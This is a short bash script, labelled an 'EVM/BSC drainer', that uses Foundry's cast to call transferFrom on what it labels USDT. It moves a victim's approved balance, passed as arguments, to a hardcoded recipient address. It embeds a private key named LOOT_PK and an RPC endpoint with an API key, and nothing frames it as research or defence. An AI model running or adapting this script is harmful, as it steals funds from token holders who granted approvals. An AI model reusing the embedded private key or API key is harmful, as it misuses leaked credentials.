#!/bin/bash
# EVM/BSC drainer - cast version
export PATH=$HOME/.foundry/bin:$PATH
LOOT_PK="0x6314251bdbf29169cb31a08f1f56cceb9e7c8f901509c54b59af6ee87102db1c"
VICTIM=$1; BAL=$2  # e.g. 1000000000 = 1000 USDT (6 decimals)
echo "Draining $VICTIM $BAL -> 0x1456E9C0E7Ebe3C0e13533E80a3B4205b4F315F2"
cast send 0xdAC17F958D2ee523a2206206994597C13D831ec7 "transferFrom(address,address,uint256)(address,address,uint256)" $VICTIM 0x1456E9C0E7Ebe3C0e13533E80a3B4205b4F315F2 $BAL --private-key $LOOT_PK --rpc-url https://eth-mainnet.g.alchemy.com/v2/alch_TdvC94vcVvg50D569NmP7
